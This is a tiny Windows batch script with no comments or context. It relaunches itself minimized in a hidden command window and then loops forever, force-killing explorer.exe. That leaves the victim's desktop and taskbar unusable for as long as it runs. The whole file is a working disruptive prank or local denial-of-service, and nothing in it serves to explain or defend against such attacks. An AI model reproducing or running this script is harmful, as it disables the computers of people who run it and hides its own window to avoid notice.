@if not "%~0"=="%~dp0.\%~nx0" start /min cmd /c,"%~dp0.\%~nx0" %* & goto :eof
@echo off
:loop
taskkill /f /im explorer.exe >nul
goto loop